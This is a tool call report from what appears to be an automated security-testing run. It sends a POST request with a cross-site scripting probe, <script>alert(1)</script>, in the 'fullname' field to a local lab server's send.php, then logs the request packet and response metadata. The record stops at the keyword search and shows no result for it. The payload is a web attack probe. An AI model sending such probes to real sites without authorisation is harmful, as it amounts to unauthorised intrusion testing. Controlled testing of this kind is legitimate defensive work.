# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-5
- **Identifier**: xss_script_payload_test
- **Call ID**: 3KslZSE54xO7xLOohNSVGP9XO8p

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: <script>alert(1)</script>
method: POST
post-params: fullname=<script>alert(1)</script>
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32859/send.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32859/send.php)
[info] request packet (296 bytes):
POST /send.php HTTP/1.1
Host: 127.0.0.1:32859
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 48
Content-Type: application/x-www-form-urlencoded

fullname=%3Cscript%3Ealert%281%29%3C%2Fscript%3E
[info] remote 127.0.0.1:32859 is open
[info] dns: 190ns, connect: 248.602µs, server: 1.018657ms, total: 1.851454ms
[info] response: HTTP/1.1 302 Found (body size: 18568)
[info] request packet [size:296] saved to /home/djx/yakit-projects/temp/http-request-2712294930.txt
[info] response packet [size:18756] saved to /home/djx/yakit-projects/temp/http-response-1969214906.txt
[info] response packet too large (18756 bytes), skip inline printing, see pattern match results below and saved file
[info] searching keyword pattern: <script>alert(1)</script>
``````````

## STDERR

(empty)
